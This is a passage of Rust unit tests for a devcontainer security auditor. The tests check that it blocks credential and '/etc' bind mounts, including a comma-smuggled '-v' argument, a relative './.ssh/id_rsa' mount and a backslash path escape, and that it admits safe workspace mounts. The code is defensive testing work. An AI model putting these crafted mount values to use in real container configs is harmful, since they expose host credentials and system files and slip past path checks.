            !win_cred_audit.admitted,
            "Windows credential bind mount must be hard-blocked when strict = false: {:?}",
            win_cred_audit.findings
        );
        assert!(win_cred_audit
            .findings
            .iter()
            .any(|f| f.field == "runArgs" && f.severity == FindingSeverity::Block));

        // Commas inside `-v` destination must not spoof `--mount` CSV keys (`source=...,type=volume`).
        let comma_vol_spec = parse_devcontainer_jsonc(
            r#"{ "image": "ubuntu:24.04", "runArgs": ["-v/etc:/host,source=cache,type=volume"] }"#,
        )
        .unwrap();
        let comma_vol_audit = evaluate_devcontainer(&comma_vol_spec, false);
        assert!(
            !comma_vol_audit.admitted,
            "attached -v with comma-separated destination must still block /etc: {:?}",
            comma_vol_audit.findings
        );
        assert!(comma_vol_audit
            .findings
            .iter()
            .any(|f| f.field == "runArgs" && f.severity == FindingSeverity::Block));

        // Dot-prefixed relative credential mounts must still hard-block after `.` normalization.
        let rel_cred_spec = parse_devcontainer_jsonc(
            r#"{ "image": "ubuntu:24.04", "mounts": ["source=./.ssh/id_rsa,target=/tmp/key,type=bind"] }"#,
        )
        .unwrap();
        let rel_cred_audit = evaluate_devcontainer(&rel_cred_spec, false);
        assert!(
            !rel_cred_audit.admitted,
            "dot-prefixed relative credential mount must hard-block when strict = false: {:?}",
            rel_cred_audit.findings
        );
        assert!(rel_cred_audit
            .findings
            .iter()
            .any(|f| f.field == "mounts" && f.severity == FindingSeverity::Block));

        // Backslash after `${localWorkspaceFolder}` is a sibling on POSIX, not a workspace descendant.
        let backslash_sibling_spec = parse_devcontainer_jsonc(
            r#"{ "image": "ubuntu:24.04", "mounts": ["source=${localWorkspaceFolder}\\secrets,target=/secrets,type=bind"] }"#,
        )
        .unwrap();
        let backslash_sibling_audit = evaluate_devcontainer(&backslash_sibling_spec, true);
        assert!(
            !backslash_sibling_audit.admitted,
            "POSIX backslash sibling of localWorkspaceFolder must be blocked in strict mode: {:?}",
            backslash_sibling_audit.findings
        );
        assert!(backslash_sibling_audit
            .findings
            .iter()
            .any(|f| f.field == "mounts" && f.severity == FindingSeverity::Block));
    }

    #[test]
    fn admits_safe_workspace_mounts_named_volumes_and_non_sensitive_prefixes() {
        let safe_json = r#"{
            "image": "ubuntu:24.04",
            "workspaceMount": "source=${localWorkspaceFolder}/./src,target=/workspace,type=bind",
            "mounts": [
                "source=${localWorkspaceFolder},target=/work,type=bind",
                "source=${containerWorkspaceFolder}/cache,target=/cache,type=bind",
                "source=cargo-cache,target=/usr/local/cargo,type=volume"
            ]
        }"#;
        let safe_spec = parse_devcontainer_jsonc(safe_json).unwrap();
        let safe_audit = evaluate_devcontainer(&safe_spec, true);
        assert!(
            safe_audit.admitted,
            "safe workspace mounts and named volumes should be admitted: {:?}",
            safe_audit.findings
        );

        // Non-sensitive sibling prefix (e.g. /etcetera) must not falsely match /etc hard-block.
        let sibling_json = r#"{
            "image": "ubuntu:24.04",
            "mounts": ["source=/etcetera/data,target=/data,type=bind"]
        }"#;
        let sibling_spec = parse_devcontainer_jsonc(sibling_json).unwrap();
        let non_strict_audit = evaluate_devcontainer(&sibling_spec, false);
        assert!(
            non_strict_audit.admitted,
            "non-sensitive sibling prefix should only warn when strict = false: {:?}",
            non_strict_audit.findings
        );
        assert!(non_strict_audit
            .findings
            .iter()
            .any(|f| f.value == "/etcetera/data" && f.severity == FindingSeverity::Warn));
    }
}
